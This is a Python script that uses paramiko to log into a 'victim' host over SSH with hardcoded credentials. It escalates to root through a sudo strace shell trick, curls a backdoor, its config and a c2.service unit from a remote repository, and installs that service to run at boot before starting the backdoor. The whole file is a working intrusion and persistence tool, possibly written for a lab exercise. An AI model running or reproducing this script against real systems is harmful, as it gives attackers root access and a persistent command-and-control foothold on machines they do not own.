import time

import paramiko

import config

# Run this script to setup the payload

target_ip = config.VICTIM_IP
port = 22
username = "user"
password = "hill"
repo_path = config.REPO_URL

# Initialize the SSH for the victim machine
victim_machine = paramiko.SSHClient()

# Automatically add the server's host key 
victim_machine.set_missing_host_key_policy(paramiko.AutoAddPolicy())

try:
    victim_machine.connect(target_ip, port=port, username=username, password=password)
    shell_channel = victim_machine.invoke_shell()

    print("Connected to host")

    time.sleep(1)
    if shell_channel.recv_ready():
        shell_channel.recv(65535)

    # perform root escalation
    shell_channel.send(b"sudo /bin/strace -o /dev/null /bin/bash -p\n")
    time.sleep(2)

    shell_channel.send(b"cd ../../bin\n")
    time.sleep(2)

    shell_channel.send("pwd\n")
    time.sleep(2)
    output = shell_channel.recv(4096).decode()
    print(output)

    # get backdoor
    backdoor_link = f"{repo_path}/main/backdoor.py\n"
    shell_channel.send((f"curl {backdoor_link}").encode())
    time.sleep(1)
    print("Backdoor has been downloaded to victim machine")

    # get config
    config_link = f"{repo_path}/main/config.py\n"
    shell_channel.send((f"curl {config_link}").encode())
    time.sleep(1)
    print("Config has been downloaded to victim machine")

    service_link = f"{repo_path}/main/c2.service\n"
    shell_channel.send((f"sudo curl -fsSL -o /etc/systemd/system/c2.service {service_link}").encode())
    print("Downloading service job...")
    time.sleep(1)

    # add victim connection to run on boot
    shell_channel.send(b"sudo systemctl daemon-reload\n")
    shell_channel.send(b"sudo systemctl enable c2.service\n")


    time.sleep(2)
    # run payload
    shell_channel.send(b"sudo systemctl start c2.service\n")

    time.sleep(1)
    shell_channel.send(b"python /bin/backdoor.py")

    print("Payload has run, use the listening terminal to access host. Ending start script.")
    time.sleep(3)

    
   

finally:
    # close the connection
    shell_channel.close()
    victim_machine.close()
